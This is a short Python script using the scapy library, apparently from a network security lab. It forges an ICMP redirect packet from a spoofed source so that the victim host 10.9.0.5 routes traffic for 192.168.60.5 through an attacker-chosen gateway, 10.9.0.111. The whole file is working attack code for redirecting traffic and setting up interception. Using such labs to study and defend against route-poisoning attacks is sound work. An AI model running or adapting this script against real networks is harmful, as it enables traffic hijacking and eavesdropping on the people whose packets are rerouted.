from scapy.all import *

ip = IP(src="10.9.0.11", dst="10.9.0.5")
icmp = ICMP(type=5, code=1)
icmp.gw = "10.9.0.111"

# The enclosed packet must match a real one the victim actually sent
ip2 = IP(src="10.9.0.5", dst="192.168.60.5")

send(ip/icmp/ip2/ICMP())
